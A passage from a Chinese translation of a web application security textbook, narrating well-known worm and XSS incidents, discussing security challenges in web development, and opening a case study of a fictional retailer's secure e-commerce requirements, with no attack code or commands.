- MySpace上的Samy蠕虫是应用程序攻击的一个经典例子，它真正让人们意识到，在网络和操作系统之后，Web应用程序是新的攻击目标。Samy蠕虫之所以如此迅速地声名狼藉，是因为它是由一个单独用户造成的，该用户凭借一些客户端脚本技能就能实施攻击。这次攻击向业界展示了Web应用程序安全事件的影响。攻击过程是这样的：Samy是一个想要扩展其在MySpace上的好友列表的用户，因此他创建了一个自我传播的跨站脚本攻击，迫使人们成为他的朋友；在24小时结束时，Samy已经积累了超过100万个朋友。这个蠕虫是跨站脚本向量的结果。Samy能够绕过MySpace的输入验证，并找到一种将代码注入MySpace的方法。MySpace过滤掉了单词*javascript*，这是代码执行所必需的。Samy将单词*javascript*拆分成两部分，并放置了代码


在一个CSS标签内。下一步是简单地指示Web浏览器加载一个MySpace URL，该URL会自动将Samy添加为好友，并稍后将他添加为访问者个人资料页面中的“英雄”。该代码利用了XMLHttpRequest，这是AJAX中使用的JavaScript对象。Samy将攻击进一步推进，意识到他可以简单地将整个脚本插入到访问用户的个人资料中，从而创建一个自我复制的蠕虫。当晚9:30，请求量超过100万，并以每几秒1000个的速率继续到达。不到一小时后，MySpace被迫下线。

- 在最近美国总统选举的激烈阶段，总统候选人Barack Obama的网站被黑客攻击；这也是网站中存在跨站脚本漏洞的结果。攻击者淡化了此事，并提到他所做的只是利用一些“编写糟糕的HTML代码”，而防止此类攻击的过滤器不足。

当今大多数网站都容易受到跨站脚本攻击。这种攻击类型是当今影响Web应用程序的最恶劣的攻击之一。除了MySpace，Facebook和Google等多个门户网站都受到了跨站脚本攻击（又称XSS）和跨站请求伪造攻击（又称CSRF）的影响。这两种攻击都可能对Web应用程序造成严重破坏，因为它们可能导致从会话劫持到拒绝服务的各种后果。我们将在第5章详细探讨这些漏洞。即使数据库也未能幸免于攻击者。事实上，数据库被认为是Web应用程序中最受攻击者瞄准的元素，因为所有信息都存储在数据库中。针对数据库的注入攻击和其他攻击正以惊人的速度上升。热门求职网站Monster.com曾遭到入侵，攻击者能够访问用户的多个姓名、密码、社会安全号码及其他个人详细信息。迈阿密海豚队网站也遭到了SQL注入攻击，该攻击还利用了多个Windows漏洞。SQL注入也是一种极其恶劣的攻击，全球近40%的网站都容易受到其影响。SQL注入可能导致数据、信用卡信息、密码以及数据库中存储的几乎所有内容被未经授权地披露。

Web应用程序安全领域的近期事件涉及蠕虫及其大规模爆发。蠕虫多年来不断演变，如今已开始针对应用程序和数据库。此前，网络蠕虫会攻击网络层，导致企业和个人网络受到攻击。这些蠕虫利用弱密码、不安全端口和服务等网络漏洞。操作系统是下一个目标，蠕虫利用操作系统及其应用程序中的缓冲区溢出漏洞，以及利用未打补丁的系统，导致全球数千台计算机被攻陷。Web应用程序安全蠕虫是新型改进的蠕虫，随着时间的推移，它们变得更加臭名昭著和危险。Web应用程序蠕虫利用Web服务器和应用程序平台中的漏洞；它们也利用数据库中存在的漏洞。有趣的是，最新的Web应用程序蠕虫中有少数具备多任务处理能力。它们会执行各种任务，例如重定向到恶意网站、窃取凭据，甚至在受感染机器上安装假冒杀毒软件，此外还会禁用每个受影响系统上的杀毒保护。

Web应用程序领域最早的蠕虫之一是Code Red蠕虫，该蠕虫于2001年7月某个时候在互联网上被观察到。该蠕虫利用了Microsoft IIS Web服务器中的缓冲区溢出漏洞。蠕虫使用任意代码来利用缓冲区溢出漏洞并感染机器。被Code Red蠕虫篡改的网站显示“HELLO! Welcome to http://www.worm.com! Hacked by Chinese!”。据报道，超过360,000个网站被Code Red蠕虫篡改。全球各组织从Code Red蠕虫中恢复所产生的估计成本高达26亿美元。

SQL Slammer蠕虫是另一种具有破坏性的蠕虫。它于2003年首次在野外被发现。SQL Slammer蠕虫导致拒绝服务攻击，并在发布后的头10分钟内感染了近75,000个系统。与Code Red蠕虫类似，Slammer利用了Microsoft SQL Server中的缓冲区溢出漏洞。该蠕虫导致互联网速度出现惊人的减慢，因为受感染的系统向互联网上的路由器发送了它们无法处理的流量，从而导致这些设备崩溃。尽管该蠕虫大小仅为376字节，但它在整个互联网上造成的损害是巨大的。Web应用程序蠕虫多年来变得更加强大，而像Gumbler蠕虫和Nine Ball蠕虫这样的最新蠕虫具有多任务处理能力，这使它们能够将用户重定向到特定网站、将恶意软件下载到用户系统中，并禁用系统中的杀毒应用程序。例如，Gumbler蠕虫会附加恶意混淆JavaScript并感染网页。这种JavaScript用于恶意重定向。

这些漏洞与日俱增。银行网站、电子邮件网站、社交网络网站和个人存储网站都被发现容易受到多种Web应用程序攻击的影响，并为攻击者提供访问极其敏感信息的途径。令人震惊的是，攻击者可能能够访问您的银行账户，从电子商务网站窃取您的信用卡号码，或通过入侵包含此类信息的网站来窃取您的身份。

### 3.4 Web应用程序安全——挑战

保障Web应用程序安全面临诸多挑战。由于Web是一种近期的现象，其安全问题在近期开始臭名昭著，这并不令人意外。让我们探讨一下在保障Web应用程序安全时所面临的一些挑战：

- 客户端控制与信任
- 创造者的痛苦
- 有缺陷的应用程序生命周期
- 意识
- Web应用程序蠕虫（如Gumbler蠕虫）通过针对全球Web应用程序和用户PC的多管齐下的攻击造成了巨大破坏。Gumbler蠕虫利用了多个网站的FTP密码，并将恶意JavaScript附加到网页上，当用户访问受影响的网页时，用户会被重定向到恶意网站，恶意软件将被下载到用户的系统中。Gumbler蠕虫还被认为会禁用用户PC上的杀毒应用程序，并安装其自己的假冒杀毒应用程序。
- 遗留代码
- 业务案例问题

#### 3.4.1 客户端控制与信任

在桌面应用程序的情况下，应用程序在一台计算机上运行的方式与其在安装的任何其他系统上运行的方式相似。开发人员控制界面，并且不依赖外部应用程序将内容传递给用户。Web应用程序与桌面应用程序在某些重要方面有所不同。在Web应用程序的情况下，使用Web浏览器来访问Web应用程序。Web浏览器是一种客户端应用程序，提供了一种在Web上查看和交互的方式。来自Microsoft的Internet Explorer、来自Mozilla基金会的Mozilla Firefox、来自Opera Software ASA的Opera以及来自Apple的Safari是有助于访问Web应用程序的几种流行浏览器。由于浏览器控制Web应用程序交付给用户的方式，Web应用程序用户受限于在浏览器环境中使用该应用程序。跨站脚本和跨站请求伪造等多种Web应用程序攻击会操纵浏览器处理HTML代码和客户端脚本（如JavaScript）的方式，攻击者利用这些方式将恶意代码注入网站，从而实施网络钓鱼攻击和会话劫持攻击等攻击。在多种情况下，Web应用程序的敌对用户可能会使用浏览器。在涉及互联网论坛网站的典型场景中，恶意用户可以将脚本注入输入字段，该脚本将存储在网站中，每当网站的其他用户访问它时，它就会窃取他们的会话，并且还会窃取用户凭据。在某些其他情况下，浏览器本身已被攻陷。这些有时被称为_浏览器中间人_攻击。例如，如果用户的计算机受到影响浏览器的恶意软件感染，那么恶意代码可能会弹出假冒银行网站，邀请用户使用其凭据登录，而恶意软件会将这些凭据传输给攻击者。

浏览器作为桌面应用程序，也存在安全漏洞。每个浏览器都有其自身的一系列漏洞。浏览器平台一直饱受各种漏洞的困扰，攻击者已成功利用这些漏洞攻击Web应用程序。例如，Apple的Safari Web浏览器存在多个问题，其浏览器引擎处理JavaScript正则表达式的方式中存在易受攻击的缓冲区溢出漏洞，因此攻击者可以恶意地将用户引导至某个网站并利用该漏洞，甚至可以在机器上远程执行代码并获得访问权限。同样，针对多个浏览器平台（特别是Internet Explorer和Mozilla Firefox）发现并编写了漏洞和利用代码。因此，浏览器安全是Web应用程序安全的首要关注点之一，因为多种Web应用程序攻击都取决于浏览器安全问题或对特定活动的不安全处理。

浏览器还带有其自身的呈现和解释机制，以及一套完全不同的安全功能。例如，Internet Explorer 8使用一种名为_XSS过滤器_的安全功能来保护用户免受跨站脚本攻击。当浏览器检测到跨站脚本攻击时，它会中和恶意脚本的执行。同样，Mozilla Firefox拥有许多有用的插件来防范跨站脚本和其他漏洞。_NoScript_是一个有用的插件，可防止恶意脚本执行，从而防止脚本注入或跨站脚本攻击。图3.4和3.5演示了Mozilla Firefox扩展“NoScript”和Internet Explorer 8的“XSS过滤器”提供的防护策略，用于防范跨站脚本攻击。





![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_76_0.png)

图 3.4 由 Mozilla 插件 NoScript 阻止的跨站脚本攻击。

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_76_1.png)

图 3.5 由 Internet Explorer 中的 XSS 过滤器阻止的跨站脚本攻击。

#### 3.4.2 创造者的阵痛

我们已经讨论过网络和主机安全。在保障网络或操作系统安全的典型场景中，创建网络设备或操作系统的组织负责确保修复漏洞和安全缺陷，并且在应用这些修复（通常称为补丁或服务包）后，设备或系统不会受到特定威胁的影响。创建路由器、防火墙、操作系统或任何其他网络设备的组织也提供大量材料，帮助保护上述设备免受威胁，而威胁在网络环境中无处不在。上述情况与 Web 应用安全场景形成鲜明对比。在 Web 应用安全方面，开发 Web 应用的组织负责应用程序的安全。在大多数情况下，创建者就是组织本身或其外包合作伙伴。在后一种情况下，应用程序的安全完全由组织负责。由于涉及自定义代码，就不会有平台或设备供应商推出的补丁/服务包或漏洞修复，将安全性纳入应用程序的全部负担都落在开发 Web 应用的组织身上。

#### 3.4.3 有缺陷的应用程序开发生命周期

应用程序开发生命周期或软件开发生命周期（通常称为 SDLC）或许是安全应用程序开发中最重要的方面。安全设计的应用程序倾向于从一开始就考虑安全需求，并在应用程序设计过程中融入安全实现，随后转化为代码，最终形成安全应用程序。当今组织面临的巨大挑战是正确处理 SDLC 中的安全部分。SDLC 通常是开发生命周期，涵盖应用程序从构思到部署并需要维护的各个阶段。图 3.6 提供了典型 SDLC 的图形表示。在典型的 SDLC 中，会看到以下基本阶段：

![](img/4d951c3c967f8c3f7a0523f47e4e9ee6_77_0.png)

图 3.6 典型软件开发生命周期。

- 需求收集
- 分析
- 设计
- 开发
- 测试
- 部署
- 维护

当今组织使用的大多数 SDLC 都不考虑安全性，或者试图将安全功能添加到已经开发好的应用程序中，这是导致不安全应用程序的主要原因。SDLC 在其步骤中未融入安全性，应用程序也不是安全设计的。从一开始，在制定需求和进行需求分析时，未评估和理解应用程序处理的关键数据面临的风险。这是不安全应用程序设计的根源。开发过程中未构建安全性，因为它在之前的阶段中被遗漏了。测试往往过度关注功能漏洞和缺陷，而未考虑安全漏洞，因为它们在应用程序的前几个阶段中未被考虑。在测试阶段结束时，我们结束安全开发流程，开始安全部署流程。在典型的 SDLC 中，安全部署也存在缺陷，因为在制定需求和设计阶段未考虑安全性。

可以清楚地看出，由于应用程序开发生命周期中忽视安全实践而导致的一系列事件，是因为 SDLC 或应用程序的开发和部署生命周期并未从应用程序开发生命周期的初始阶段就考虑安全性。

#### 3.4.4 意识

Web 应用程序开发人员本质上关注 Web 应用程序的功能部分。这些开发人员通常不了解 Web 应用程序安全概念和实践，例如用于防止跨站脚本攻击和 SQL 注入攻击的输入验证。许多开发人员也不了解安全编码实践，例如参数化 SQL 查询、应用程序加密密钥管理以及记录应用程序中的安全相关信息，而这构成了 Web 应用程序安全的关键方面。此外，组织不花时间和资源培训开发人员在开发应用程序时融入安全编码实践，因此开发人员对已潜入应用程序的漏洞或威胁对应用程序可能产生的影响知之甚少或一无所知。教育开发人员是 Web 应用程序安全的关键挑战之一，因为这可能产生严重且深远的后果。

#### 3.4.5 旧代码

旧应用程序始终是任何组织都难以应对的挑战。银行、航空公司和其他组织面临着 Web 应用程序安全最大的对抗力量之一：旧应用程序问题。组织在 Web 出现并改变商业格局之前，就已经使用应用程序进行业务运营多年了。曾经是多个组织命脉的大型机应用程序，如今已变得难以运行和维护。但变革总是备受怀疑，在某些情况下，短期内无法进行变革，因为这些旧应用程序已深植于组织的文化中，并与组织的计算机系统无处不在。

航空公司在更换旧系统时面临巨大问题，因为其客户信息、预订信息和其他关键任务功能均由旧系统处理，并且随着时间的推移，数百万条数据记录已成为系统的一部分。更改此类系统将涉及多个方面。这涉及彻底改造整个应用程序并用新系统替换它。这包括将现有数据迁移到新系统，确保过渡平稳，并与已淘汰的数据库和编程语言进行接口。所有这些都必须在尽可能短的停机时间内完成，因为航空业是 24x7x365 行业，无法承受哪怕一分钟的时间损失。

安全性并非过去旧应用程序的重要考虑因素。当时应用程序的覆盖范围非常有限，用户对这些系统发起攻击的意识也有限。这些应用程序与互联网等媒介的连接是无法想象的。在开发这些应用程序时，可访问性、强密码、关键信息日志记录和加密都不是关键考虑因素，缺乏这些安全措施使得这些应用程序在当今的互联网世界中变得脆弱。组织也发现很难替换这些应用程序或以任何方式干扰它们，因为它们对组织的运行至关重要，对其进行任何实验都可能带来灾难性后果。

#### 3.4.6 商业案例问题

在考虑应用程序时，大多数组织都强调应用程序的功能。这很容易理解，因为应用程序的功能是其基本方面。应用程序中的功能缺陷或错误会导致应用程序无法用于其主要目的和目标。功能对管理层也有很大影响。管理层会确保消除所有障碍，以纠正或确保应用程序的功能中没有任何差异。一旦涉及功能，预算批准和人力需求就很容易获得批准。这是因为功能是业务需求和要求的问题，在为应用程序制定商业案例时需要居于首要地位。Web 应用程序安全往往略有不同。

安全性并非管理层视为阻碍的东西。安全性是一种属性，它不会阻碍应用程序的运行，或者（错误地）被认为在存在时不会增加额外价值。管理层很难理解为什么一个功能运行完好的应用程序需要额外的努力和支出来融入安全性。全世界的 Web 应用程序都遭受这种现象的影响，即管理层在发生安全漏洞之前不会意识到 Web 应用程序安全的好处，之后管理层才被迫考虑将安全性纳入应用程序。在这个阶段，融入安全性或修复安全漏洞变得繁琐且昂贵，并且需要花费更多时间和精力来尝试将安全性装入已经构建的应用程序结构中。

必须指出，虽然安全性本身并非产生收入的活动，但缺乏安全性可能导致严重的财务和声誉侵蚀。如果安全性是组织的强项，该组织可以在竞争对手中获得巨大优势。任何希望与能够提供强大安全实践优势的其他组织合作的组织，都将通过安全性增加更大价值。

### 3.5 总结

在本章中，我们探讨了 Web 应用程序的演变，并简要了解了 Java 作为首选 Web 应用程序开发环境的流行程度。简要探讨了组织信息安全实践，其中通过使用组织信息安全实践举例说明了纵深防御的概念。讨论了 Web 应用程序安全的必要性，并探讨了 Web 应用程序安全必要性的原因。详细讨论了组织和个人面临的 Web 应用程序安全的关键挑战。我们还深入探讨了 Web 应用程序安全与网络或主机安全不同的原因。组织因多起 Web 应用程序安全事件而对 Web 应用程序安全的推动力也进行了详细讨论。





## 第 4 章

## Web 应用安全—案例研究

在本章中，我们将深入探讨一个体现本书前提的案例研究。我们将探讨一家假想在线零售公司对安全电子商务应用程序的需求。本章将探讨该公司当前电子商务应用程序面临的问题，并突出其新应用程序中计划构建的安全性和集成功能。

### 4.1 业务需求—电子商务应用程序

#### 4.1.1 公司

Panthera Retail 是美国西海岸最负盛名的零售品牌之一。Panthera 是消费电子产品和家电领域的家喻户晓的品牌。Panthera 是一家家族企业，最初是一家实体店公司，并迅速将其业务扩展到加利福尼亚州、内华达州、俄勒冈州和华盛顿州的 200 多家零售店。现任董事会主席大卫·约翰逊于 1980 年创立了该公司。Panthera 的现任 CEO 是主席的儿子安德鲁·约翰逊。Panthera 引以为豪的是其及时和无可挑剔的客户服务，这是其在消费电子和零售领域占据主导地位的主要原因。

1998 年，为顺应 dot-com 热潮和电子商务革命的需求，Panthera 管理层决定尝试电子商务解决方案。他们从一家软件供应商处实现了名为 Merchant Plus E-Commerce Pro 的专有解决方案，并一直沿用至今进行电子商务运营。尽管 Panthera 在电子商务之初对电子商务概念取得了一些成功，但技术的快速发展和瞬息万变的市场环境使 Panthera 面临诸多问题。一些主要问题如下：

- 专有解决方案
- 供应商锁定
- 安全漏洞
- 缺乏支持—安全合规
- 集成问题
- 容量问题

##### 4.1.1.1 专有解决方案

供应商开发的最初电子商务应用程序是 20 世纪 90 年代末的一种专有解决方案。供应商使用专有解决方案和工具开发了该应用程序，从而确保 Panthera 无法对代码进行任何更改。此外，Panthera 不拥有现有解决方案的代码库，也无法确保从供应商处对现有应用程序进行维护和升级。

##### 4.1.1.2 供应商锁定

最初的电子商务应用程序由供应商在专有操作环境下开发，使用了专有工具、数据库和文件格式，且供应商对应用程序代码拥有完全控制权。供应商过去曾向 Panthera 收取应用程序的许可和维护费用。根据许可条款，Panthera 被迫向供应商请求更改、维护和升级，且相关费用高昂。此外，由于专有工具和操作环境的限制和支持不足，供应商无法提供某些功能。

##### 4.1.1.3 安全漏洞

最近，另一家使用类似应用程序的零售商遭到黑客攻击。黑客能够闯入电子商务解决方案。该零售商因应用程序安全性松懈而前景堪忧。该应用程序本身也容易受到病毒和恶意软件的攻击，因为操作系统和应用程序组件对病毒和恶意软件极易受损。Panthera 非常担心其客户信息的安全。

##### 4.1.1.4 缺乏安全合规支持

作为一家大型商户，Panthera 必须遵守通常称为 PCI-DSS 的支付卡行业数据安全标准。Panthera 的收单银行 AmericoBanc 已指示 Panthera 获得支付卡行业标准的合规性和认证。Panthera 的当前应用程序不支持 PCI 合规性。Panthera 必须遵守 PCI 标准，否则将面临收单银行以及 Visa 和 MasterCard 等支付品牌处以的高额罚款。

##### 4.1.1.5 集成问题

Panthera 正在使用一款企业级会计和库存管理应用程序，该应用程序旨在为类似 Panthera 的实体提供财务会计、管理会计、MIS 报告、门店库存管理和电子商务库存管理等端到端管理。不幸的是，Panthera 发现电子商务应用程序与库存应用程序无法集成，因为电子商务应用程序本质上高度专有，并不提供与现代应用程序集成所需的集成功能。在这两个应用程序之间定期传输数据需要一项昂贵且繁琐的流程，由于库存管理对 Panthera 这样的商户至关重要，他们最终不得不执行多项冗余任务以确保库存记录更新。集成也是 Panthera 的优先事项之一。

##### 4.1.1.6 容量问题

当前应用程序是 2000 年设计的。自那时以来，互联网飞速发展，Panthera 未能跟上电子商务革命的步伐。当前应用程序无法处理大量流量和交易量。当交易量很大时，该应用程序使用和管理起来极其缓慢且麻烦。尽管 Panthera 一直在升级其硬件，但应用程序的速度和可靠性仅有微乎其微的提升。已有多名客户就此问题向 Panthera 投诉，Panthera 对其在客户服务方面享有盛誉的声誉深感担忧。

#### 4.1.2 现有应用程序环境

Panthera 当前使用的电子商务应用程序名为 Merchant Plus E-Commerce Pro。该应用程序于 2000 年 dot-com 和电子商务热潮的高峰期实施。出于之前列出的几个原因，该应用程序严重不足以满足 Panthera 当前的需求。在多名客户基于其在 Panthera 电子商务应用程序上的体验对该组织提出投诉后，Panthera 管理层已认真对待这一情况。当前应用程序包含以下组件：

- Web 服务器
- 数据库服务器
- 电子邮件和消息服务器

##### 4.1.2.1 Web 服务器

Panthera 托管的电子商务应用程序运行在本质上专有的操作系统上。Web 服务器是一个过时的服务器版本，服务器平台供应商已为其停止支持。此外，Panthera 的系统只能支持系统可扩展性、可用性和可管理性方面的有限机会。系统只能在主内存或辅助内存要求方面进行升级。由于现有系统的性质和限制，只能进行水平扩展。

就应用程序性能而言，Panthera 希望将应用程序升级到 Web 服务器的最新版本，但现有电子商务应用程序供应商表示，该应用程序不支持同一操作系统和 Web 服务器平台的未来版本。电子商务应用程序供应商表示，如果要重新设计应用程序以支持最新的操作系统和 Web 服务器平台，将产生巨大的成本影响。这一情况给 Panthera 管理层带来了沉重的负担。由于现有系统缺乏技能，且当前使用的专有系统正在消失，Panthera 的 IT 专业人员、架构师和其他人正倾向于在开源服务器和操作系统上采用开源解决方案，因为新操作系统和 Web 服务器的许可成本也非常昂贵。

##### 4.1.2.2 数据库服务器

数据库服务器是 Panthera 当前电子商务应用程序中的另一个关键组件。电子商务应用程序使用的数据库也是一个过时的版本，支持有限。Panthera 的数据库系统是一个专有数据库系统，一直饱受许多问题的困扰。尽管数据库是关系型数据库，但供应商的专有扩展阻碍了 Panthera 电子商务应用程序在数据库端的可扩展性和可扩展性。数据库的另一个相关问题是其与当前/最流行的 SQL 标准版本不兼容。因此，对电子商务应用程序的扩展非常困难，并阻碍了数据库端在性能、搜索以及其他创建、更新和删除（CRUD）操作方面的活动。此外，电子商务应用程序供应商表示，该应用程序未与较新版本的数据库进行过测试。

##### 4.1.2.3 电子邮件和消息服务器

当前的电子商务 Web 应用程序使用电子邮件和消息服务器进行诸如注册用户账户和为成功交易发送发票等活动。该电子邮件和消息服务器无法处理电子商务应用程序上日益增加的交易数量，Panthera 不断发现自己在与该服务器的容量限制作斗争，且电子邮件无法发送给客户。

#### 4.1.3 安全的重要性

我们在介绍公司时之前讨论过，Panthera 有必要在组织内建立强大的信息安全实践。推动安全的原因如下：

- 在线商户中安全事件的当前趋势
- 安全合规性和法规

##### 4.1.3.1 安全事件

最近，另一家使用类似应用程序的零售商遭到黑客攻击。黑客使用 SQL 注入攻击闯入了电子商务解决方案，并窃取了超过 5000 个用户名、密码和信用卡号码。该应用程序易受多种 Web 应用程序漏洞的影响，例如跨站点脚本和 SQL 注入。该零售商因应用程序安全性松懈而前景堪忧。此外，该应用程序本身也容易受到病毒和恶意软件的攻击，因为操作系统和应用程序组件对病毒和恶意软件极易受损。Panthera 非常担心其客户信息的安全。





##### 4.1.3.2 安全合规与法规

Panthera 作为一家大型商户，需要遵守支付卡行业数据安全标准（PCI-DSS）。Panthera 的收单行 AmericoBanc 已指示 Panthera 获得支付卡行业标准的合规性和认证。Panthera 的当前应用程序不支持 PCI 合规性。例如，该应用程序不支持存储信用卡信息的加密、强密码和日志记录要求，这些都是 PCI-DSS 的一部分。Panthera 必须遵守 PCI 标准，否则将面临收单行及 Visa 和 MasterCard 等支付品牌处以的高额罚款。它不提供安全数据存储、密码管理功能、输入验证以及其他几项安全要求等多种功能，而这些都是 PCI 合规性所必需的。供应商能够在应用程序中添加一些所需功能，但当前电子商务应用程序将不支持大部分安全要求。PCI 是商户最重要的合规要求之一；因此，Panthera 对其当前电子商务应用程序的 PCI 合规进度状况感到十分担忧。

#### 4.1.4 Panthera 的信息安全计划

Panthera 的管理层已决定确保整个组织的信息安全实践达到世界一流水平。他们任命了一位新的首席信息安全官 Shaun Woolworth，他将负责在整个组织中灌输信息安全文化。

安全不是一次性事件或一次性活动。它是一项持续活动，需要专注且有纪律的努力，以确保每个运行环境中固有的众多安全风险得到适当且基于其价值的处理。风险管理在安全的有效实施中起着关键作用，因为它帮助组织了解哪些是关键信息资产，以及哪些威胁可能攻击这些关键资产，从而根据风险的价值实施适当的安全控制。因此，Woolworth 先生制定了一项考虑了整个组织的计划。Panthera 的业务遍布西海岸，安全是其每个地点的重要要求，因为它们在这些所有地点都会接触到敏感数据。Woolworth 先生概述的一些广泛计划如下：

- 物理安全
- 网络安全
- 主机安全
- 应用程序安全

##### 4.1.4.1 物理安全

物理安全是一项重要考量，即使对于像 Panthera 这样的商户门店也是如此。每家 Panthera 商店都有一个活跃的处理环境，因为其销售点（POS）解决方案已在商店内全部部署，随后会同步到 Panthera 总部的中央服务器。需要为员工部署物理访问控制系统，以确保只有授权员工才能进入这些商店中的处理环境等敏感区域。由于 Panthera 在商店中严重依赖无线网络，无线接入点需要受到保护，防止遭受物理滥用和不当行为。其他物理安全控制包括在商店某些关键区域部署摄像头。Panthera 为其总部规划了类似的物理安全控制。

##### 4.1.4.2 网络安全

对于像 Panthera 这样的大型商户运营，网络安全是一项重要考量。Panthera 在美国西海岸各地拥有多家门店。这些门店连接到位于加利福尼亚州库比蒂诺的 Panthera 总部，总部设有 Panthera 的网络运营中心和数据中心，所有网络设备和服务器均从此处管理。门店中的 POS（账单服务器）服务器与库比蒂诺位置的中央 POS 服务器进行同步。Panthera 的零售运营通过 MPLS 网络连接。库比蒂诺的数据中心还托管电子商务 Web 服务器和数据库服务器，此外还有 POS 账单服务器和数据库服务器。Panthera 的 IT 安全团队必须确保所有网络设备（如防火墙、路由器等）都配置了强规则或访问控制列表，以确保仅允许业务所需的流量进出网络。设备配置也是一项关键要求。必须删除默认用户名和密码，设备管理必须通过加密通道（SSH、HTTPS）进行，并且设备需要更新到最新的固件和补丁，以修复设备先前版本中的任何漏洞。Panthera 还需要确保其入侵防御系统配备了最新的攻击签名，并且入侵防御系统的警报会得到积极调查。无线网络也是 Panthera 运营中的一个争议点。无线接入点需要配置为最佳安全性。Panthera 已决定将加密传输要求从 WEP 升级到 WPA2。

##### 4.1.4.3 主机安全

Panthera 已决定采用严格的主机安全计划，以保护其环境中的所有操作系统。主机安全是 Panthera 整体安全计划中极其重要的一个方面。操作系统需要受到病毒和恶意软件的防护。此外，还需要采用操作系统加固等多种其他安全措施，以确保操作系统不易受到攻击。Panthera 还在部署日管理解决方案，以收集所有操作系统和网络设备的日志，并将其汇总到中央日志服务器。该日志管理应用程序还将配置为在检测到这些系统中任何异常活动时发出警报。还将为操作系统部署文件完整性监控应用程序，以确保对操作系统中敏感文件的篡改会作为警报提出，并将积极调查和修复。补丁管理也是操作系统的一项重要考量。开发组织会定期为所有操作系统平台发布补丁。这些补丁需要在暂存环境中进行测试，暂存环境是一种专用环境（不同于生产环境），用于模拟补丁对操作系统及其应用程序的影响。测试完成后，这些补丁需要以有组织的方式应用到组织中的所有系统。关键安全补丁需要快速部署，以确保在补丁部署之前不会利用操作系统中的任何漏洞。

WEP 和 WPA/WPA2 是无线网络安全加密算法，允许无线网络中的流量被加密，且没有有效密钥的用户无法登录到网络。WEP 已被证明是一种不安全的算法，并推荐在无线网络中使用 WPA/WPA2

操作系统加固是一个过程，通过禁用或删除操作系统中不必要的或不安全的服务，从而确保操作系统不那么容易受到攻击。例如，Telnet 已知是一种不安全的协议。禁用 Telnet 可以减少攻击者利用该协议众多弱点的机会。

##### 4.1.4.4 应用程序安全

由于其不断增长的电子商务运营，Panthera 的管理层特别重视应用程序安全。Panthera 的管理层决定开发和部署一个定制的电子商务应用程序，该应用程序从创建之初就实施了安全性。该应用程序的要求已在第 4.2 节和第 6 章中概述。

### 4.2 概述应用程序要求

新电子商务应用程序的要求在一份请求提案书（通常称为 RFP）中详细说明。RFP 本质上是对供应商的邀请，通常通过投标过程，要求其针对特定产品或服务提交提案。RFP 还包括所需产品或服务的规格。在 Web 应用程序术语中，RFP 将详细说明所需 Web 应用程序的规格，描述一些功能性和非功能性要求。RFP 通常是客户/请求组织初步需求规格的基础。Panthera 对所设想电子商务应用程序的要求在下一节中提到的 RFP 中有详细说明。

#### 4.2.1 请求提案书

##### 4.2.1.1 目的

Panthera Retail 希望通过部署合适的电子商务应用程序，确保其在互联网上拥有强大的影响力。电子商务应用程序应促进 Panthera 产品向美国各地现有和新客户的销售。电子商务应用程序应确保客户能够方便且安全地订购 Panthera 零售提供的各种产品。电子商务应用程序还应以用户友好且安全的方式促进信用卡支付、礼品卡支付和折扣券的使用。电子商务应用程序还应能够处理大量交易，因为一年中的某些季节预计会有大量交易。最后，电子商务必须安全，并符合 Panthera 业务领域所需的安全合规要求。

##### 4.2.1.2 用户

Panthera 所设想电子商务应用程序的最终用户和管理用户的详细档案在表 4.1 和表 4.2 中有详细说明。

##### 4.2.1.3 通信接口

Panthera 计划通过 PayM 建立支付处理，PayM 是一家信誉良好的信用卡支付处理公司，是 Panthera 收单行 BancoAmerica 的子公司。The



# 表 4.1 Panthera 电子商务应用程序的用户角色和类型

| Users | Description |
| :--- | :--- |
| E-commerce visitors | E-commerce visitors are not account holders in the e-commerce application. They will be visitors to browse through Panthera's product offerings |
| Individual e-commerce account holders | Individual e-commerce account holders are registered users, who will utilize their registered accounts with Panthera's e-commerce site to make purchases for electronic appliances |
| Corporate account holders | Corporate account holders who would utilize Panthera's e-commerce application place orders for electronic appliances |

# 表 4.2 Panthera 电子商务应用程序的管理用户角色

| Administrative Users | Description |
| :--- | :--- |
| User management team | These users will be responsible for performing the following activities:<br>• User verification<br>• Password resets—to reset locked user accounts<br>• User order tracking and order management |
| Inventory management team | Product management users will be responsible for performing the following actions:<br>• Insertion/deletion/updating of product details with information on the e-commerce application<br>• Updating of discounts/season specials/clearance sales for specific products |
| Accounting and billing team | The users from the accounting and billing team will be responsible for performing the following actions:<br>• Reports on item sales based on speed of items sold (fast-selling, slow-selling items, etc.)<br>• Page hits for products—to provide more coverage to products that are more widely searched<br>• User reports—to track the number of users and their shopping patterns |
| Application super-administrator | The application super-administrator should be able to perform the following activities with the e-commerce application:<br>• Creating, updating, and deleting other administrative users in the application<br>• Read access to application logs from all users/administrative users in the application |

envisaged e-commerce application should fully support the integration of payment processing to PayM. PayM will provide the necessary APIs for the same.

##### 4.2.1.4 建议书中的安全要求

The RFP laid out by Panthera details several functional requirements for the e-commerce application. The RFP has also provided a special emphasis on the required security capabilities of the application. The security requirements laid out in the RFP have been developed based on industry standard security requirements for Web applications. As the primary focus of this text is on the security implementation for a Web application, we will concentrate on the security requirements laid out in Panthera's RFP. The security requirements are enumerated based on Table 4.3.

# 表 4.3 Panthera RFP 中的安全要求

| Security Requirement | Description |
|---|---|
| User authentication and authorization management | The e-commerce application should implement authentication and authorization mechanisms based on a business “need-to-know.” The application should facilitate a single-authentication mechanism, which utilizes complex passwords, session timeouts, password expiration, password resets, and password history. These requirements apply to administrative users of the application as well. The e-commerce application should implement strong session management and should protect user sessions from being hijacked or stolen. The application should enforce a strong authorization mechanism, where only authenticated users who are authorized to view certain pages of the application or perform certain actions are able to do so. This authorization mechanism, for administrative users, must be based on their role. The e-commerce application should be configured to work with encryption mechanisms for transmission over the Internet. The application should facilitate the use of HTTPS (SSL/TLS). |
| Data protection functionality | The e-commerce application must facilitate the storage of credit card information of customers and other user information and consequently must facilitate the secure storage of the said data. The e-commerce application must be designed to protect the gift card numbers, which are stored in the database. Gift card numbers are used by customers to purchase items in Panthera’s online store. User passwords stored in the database must be protected against disclosure. The e-commerce application should also be created to facilitate the use of encryption key management practices. |
| Secure coding practices | The e-commerce application needs to be developed with the latest industry-standard best practices for secure coding practices utilized for developing the e-commerce application. |
| Logging and log management | The e-commerce application must be developed with a comprehensive logging capability. The application should log all critical and essential details like user logins, invalid login attempts, password resets, administrative activities, access to user information, and inventory information. The logs must provide the necessary information like time and date, user information, success/failure indication, and data or component accessed. The application should also provide logging information about application errors and exceptions. |

